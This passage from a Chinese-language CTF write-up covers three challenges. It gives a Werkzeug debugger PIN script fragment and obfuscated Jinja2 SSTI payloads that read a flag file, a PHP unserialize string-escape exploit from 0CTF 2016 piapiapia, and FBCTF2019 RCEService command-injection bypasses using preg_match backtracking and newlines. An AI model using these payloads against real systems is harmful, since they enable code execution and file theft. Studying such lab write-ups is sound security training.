for bit in chain(probably_public_bits, private_bits):
    if not bit:
        continue
    if isinstance(bit, str):
        bit = bit.encode('utf-8')
    h.update(bit)
h.update(b'cookiesalt')

cookie_name = '__wzd' + h.hexdigest()[:20]

num = None
if num is None:
    h.update(b'pinsalt')
    num = ('%09d' % int(h.hexdigest(), 16))[:9]

rv = None
if rv is None:
    for group_size in 5, 4, 3:
        if len(num) % group_size == 0:
            rv = '-'.join(num[x:x + group_size].rjust(group_size, '0')
                          for x in range(0, len(num), group_size))
            break
    else:
        rv = num

print(rv)
```

```
import os d
os.popen("cat /this_is_the_flag.txt").read()
```

解法二:

```
{{''.__class__.__bases__[0].__subclasses__()[75].__init__.__globals__['__builtins__']['__imp'+'ort__']('o'+'s').listdir('/')}}
```

用listdir看根目录有哪些文件

然后就直接读文件:

```
{{x.__init__.__globals__['__builtins__'].open('/this_is_the_fl'+'ag.txt').read()}}
```

解法三:

```
{{((lipsum.__globals__.__builtins__['__i''mport__']('so'[::-1])['p''open']("\x63\x61\x74\x20\x2f\x74\x68\x69\x73\x5f\x69\x73\x5f\x74\x68\x65\x5f\x66\x6c\x61\x67\x2e\x74\x78\x74")).read())}}
```

![](https://cdn.nlark.com/yuque/0/2024/png/38853450/1707829835018-44bcc029-d01b-4c84-a9e0-6d255050936a.png)

## [0CTF 2016]piapiapia

这题经典反序列化字符串逃逸（先序列化，在触发反序列化

我们先注册，登陆。

利用先序列化，然后再触发反序列化实现逃逸

update.php:

```
<?php
	require_once('class.php');
	if($_SESSION['username'] == null) {
		die('Login First');
	}
	if($_POST['phone'] && $_POST['email'] && $_POST['nickname'] && $_FILES['photo']) {

		$username = $_SESSION['username'];
		if(!preg_match('/^\d{11}$/', $_POST['phone']))
			die('Invalid phone');

		if(!preg_match('/^[_a-zA-Z0-9]{1,10}@[_a-zA-Z0-9]{1,10}\.[_a-zA-Z0-9]{1,10}$/', $_POST['email']))
			die('Invalid email');

		if(preg_match('/[^a-zA-Z0-9_]/', $_POST['nickname']) || strlen($_POST['nickname']) > 10)   //
			die('Invalid nickname');

		$file = $_FILES['photo'];
		if($file['size'] < 5 or $file['size'] > 1000000)
			die('Photo size error');

		move_uploaded_file($file['tmp_name'], 'upload/' . md5($file['name']));
		$profile['phone'] = $_POST['phone'];
		$profile['email'] = $_POST['email'];
		$profile['nickname'] = $_POST['nickname'];
		$profile['photo'] = 'upload/' . md5($file['name']);

		$user->update_profile($username, serialize($profile));  // 可控
		echo 'Update Profile Success!<a href="profile.php">Your Profile</a>';
	}
	else {
?>
<!DOCTYPE html>
<html>
<head>
   <title>UPDATE</title>
   <link href="static/bootstrap.min.css" rel="stylesheet">
   <script src="static/jquery.min.js"></script>
   <script src="static/bootstrap.min.js"></script>
</head>
<body>
	<div class="container" style="margin-top:100px">
		<form action="update.php" method="post" enctype="multipart/form-data" class="well" style="width:220px;margin:0px auto;">
			<img src="static/piapiapia.gif" class="img-memeda " style="width:180px;margin:0px auto;">
			<h3>Please Update Your Profile</h3>
			<label>Phone:</label>
			<input type="text" name="phone" style="height:30px"class="span3"/>
			<label>Email:</label>
			<input type="text" name="email" style="height:30px"class="span3"/>
			<label>Nickname:</label>
			<input type="text" name="nickname" style="height:30px" class="span3">
			<label for="file">Photo:</label>
			<input type="file" name="photo" style="height:30px"class="span3"/>
			<button type="submit" class="btn btn-primary">UPDATE</button>
		</form>
	</div>
</body>
</html>
<?php
	}
?>
```

这里利用nickname实现字符串逃逸然后触发羡慕反序列中的base64_encode(file_get_contents($profile['photo']));实现任意文件读取，我们看到config.php里面有flag，所以我们就打算读config.php

profile.php:

```
<?php
	require_once('class.php');
	if($_SESSION['username'] == null) {
		die('Login First');
	}
	$username = $_SESSION['username'];  // sessionusername
	$profile=$user->show_profile($username);  //$username=
	if($profile  == null) {
		header('Location: update.php');
	}
	else {
		$profile = unserialize($profile);      // 触发反序列化 进行反序列化攻击
		$phone = $profile['phone'];
		$email = $profile['email'];
		$nickname = $profile['nickname'];      //
		$photo = base64_encode(file_get_contents($profile['photo'])); //  逃逸photo出来即可
?>
<!DOCTYPE html>
<html>
<head>
   <title>Profile</title>
   <link href="static/bootstrap.min.css" rel="stylesheet">
   <script src="static/jquery.min.js"></script>
   <script src="static/bootstrap.min.js"></script>
</head>
<body>
	<div class="container" style="margin-top:100px">
		<img src="data:image/gif;base64,<?php echo $photo; ?>" class="img-memeda " style="width:180px;margin:0px auto;">
		<h3>Hi <?php echo $nickname;?></h3>
		<label>Phone: <?php echo $phone;?></label>
		<label>Email: <?php echo $email;?></label>
	</div>
</body>
</html>
<?php
	}
?>
```

有因为nickname有下面这个正则表达式，所以我们采用数组绕过，但是我们采用数组绕过的同时，我们这里本来是字符串，变成了数组，我们逃逸就要发生变化。

```
		if(preg_match('/[^a-zA-Z0-9_]/', $_POST['nickname']) || strlen($_POST['nickname']) > 10)   //
			die('Invalid nickname');
```

加一个}使得数组传入闭合

```
<?php
highlight_file(__file__);

function filter($string) {  // 过滤器
    $escape = array('\'', '\\\\');   //   '\\
    $escape = '/' . implode('|', $escape) . '/';  //    生成正则  implode是用分隔符|连成一个字符串 /'|\\/
    $string = preg_replace($escape, '_', $string);  // string
    $safe = array('select', 'insert', 'update', 'delete', 'where');
    $safe = '/' . implode('|', $safe) . '/i';     //   /select|insert|update|delete|where/i
    return preg_replace($safe, 'hacker', $string);   //  这些字符替换为hacker
}

$profile['phone'] = $_POST['phone'];
$profile['email'] = $_POST['email'];
//$profile['nickname'] = 'hardearawherewherewherewherewherewherewherewherewherewherewherewherewherewherewherewherewherewherewherewherewherewherewherewherewherewherewherewherewherewherewherewherewhere";s:5:"photo";s:10:"config.php";}';

$profile['nickname']=array('wherewherewherewherewherewherewherewherewherewherewherewherewherewherewherewherewherewherewherewherewherewherewherewherewherewherewherewherewherewherewherewherewherewhere";}s:5:"photo";s:10:"config.php";}');

$profile['photo'] = 'config';
//$profile['photo'] = 'upload/' . md5($_POST['name']);
echo serialize($profile);
$pop = serialize($profile);
echo "</br>";
echo filter($pop);
echo unserialize($pop);
?>
```

然后数组传入就可以了

![](https://cdn.nlark.com/yuque/0/2024/png/38853450/1708069592163-0fb88eb6-4bdc-441c-ba3c-2b0ea97cfba6.png)

访问profile.php拿到flag

## [FBCTF2019]RCEService

关于preg_match绕过解题方法

解法一:

回溯多次绕过的解法

```
import requests
### 不知道为啥这里用 || 不可以执行我们的命令
payload = '{"cmd":"/bin/cat /home/rceservice/flag","nayi":"' + "a"*(1000000) + '"}' ##超过一百万，这里写一千万不会出结果。

res = requests.post("http://2b98f8ab-c3ec-47a4-8464-e1ac640b42b9.node5.buuoj.cn:81/", data={"cmd":payload})
print(res.text)
```

解法二:

%0a换行绕过解法

因为preg_match函数只匹配一行，所以换行后就不会再次匹配了

````
/?cmd={%0a"cmd":"/bin/cat /home/rceservice/flag"%0a}
	```
````
